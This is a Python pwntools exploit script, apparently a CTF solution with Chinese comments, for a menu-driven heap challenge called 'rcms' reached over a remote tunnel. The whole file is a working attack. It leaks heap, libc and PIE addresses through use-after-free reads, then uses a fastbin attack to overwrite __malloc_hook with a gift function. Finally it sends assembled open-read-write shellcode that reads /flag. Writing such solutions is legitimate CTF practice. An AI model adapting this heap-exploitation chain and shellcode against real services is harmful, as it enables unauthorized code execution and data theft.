#!/usr/bin/env python3
# rcms 远程打靶（Kali pwntools 连宿主机 SSL 隧道 192.168.110.1:1337）
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

libc = ELF('/home/kali/ctf/rcms/libc223/libc.so.6')
MALLOC_HOOK = libc.sym['__malloc_hook']   # 0x3c4b10
UNSORTED_LEAK_OFF = 0x3c4b78             # main_arena+0x58
GIFT_OFF = 0xfd8
HEAP_OFF = 0x2040                        # socket/remote (本地 pipe 是 0x1040)

def start():
    return remote('192.168.110.1', 1337)

def menu(i):
    p.sendlineafter(b'5.exit', str(i).encode())

def add(idx, size, data):
    menu(1)
    p.sendlineafter(b'which one do u want to connect:', str(idx).encode())
    p.sendlineafter(b'how much time do u want:', str(size).encode())
    p.sendafter(b'plz input cmd:', data)

def free(idx):
    menu(2)
    p.sendlineafter(b'which connection do u want to delet:', str(idx).encode())

def change(idx, data):
    menu(3)
    p.sendlineafter(b'which connection do u want to change:', str(idx).encode())
    p.sendafter(b'plz input ur cmd:', data)

def show(idx):
    menu(4)
    p.sendlineafter(b'which connection do u want to show:', str(idx).encode())
    data = p.recvuntil(b'show connection', drop=True)
    return data[1:-1]

p = start()

# 1. leak heap
add(0, 0x60, b'C' * 0x60)
add(1, 0x60, b'D' * 0x60)
free(0); free(1)
leak = u64(show(1).ljust(8, b'\x00'))
heap_base = leak - HEAP_OFF
log.info('heap_base = %#x', heap_base)

# 2. leak libc
add(2, 0x430, b'A' * 0x430)
add(3, 0x430, b'B' * 0x430)
free(2)
libc_leak = u64(show(2).ljust(8, b'\x00'))
libc_base = libc_leak - UNSORTED_LEAK_OFF
log.info('libc_base = %#x', libc_base)

# 3. leak PIE via gift chunk
add(4, 0x20, b'E' * 0x20)
free(4)
change(4, p64(heap_base).ljust(0x20, b'\x00'))
add(5, 0x20, b'F' * 0x20)
add(6, 0x20, b'\x41')
gift = u64((b'\xd8' + show(6)[1:]).ljust(8, b'\x00'))
pie_base = gift - GIFT_OFF
log.info('gift = %#x  pie_base = %#x', gift, pie_base)

# 4. fastbin attack -> __malloc_hook = gift
malloc_hook = libc_base + MALLOC_HOOK
fake_chunk = malloc_hook - 0x23
add(7, 0x60, b'G' * 0x60)
free(7)
change(7, p64(fake_chunk).ljust(0x60, b'\x00'))
add(8, 0x60, b'H' * 0x60)
add(9, 0x60, b'\x00' * 0x13 + p64(gift))

# 5. trigger malloc -> gift -> ORW shellcode
sc = asm('''
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 0x67616c662f
    push rax
    mov rdi, rsp
    mov rax, 2
    syscall
    mov rdi, rax
    mov rsi, rsp
    mov rdx, 0x100
    xor rax, rax
    syscall
    mov rdx, rax
    mov rdi, 1
    mov rax, 1
    syscall
    mov rax, 60
    syscall
''')

menu(1)
p.sendlineafter(b'which one do u want to connect:', b'10')
p.sendlineafter(b'how much time do u want:', b'96')
p.recvuntil(b'what are u want say to me?')
p.send(sc)
out = p.recvall(timeout=5)
print(out)
p.close()
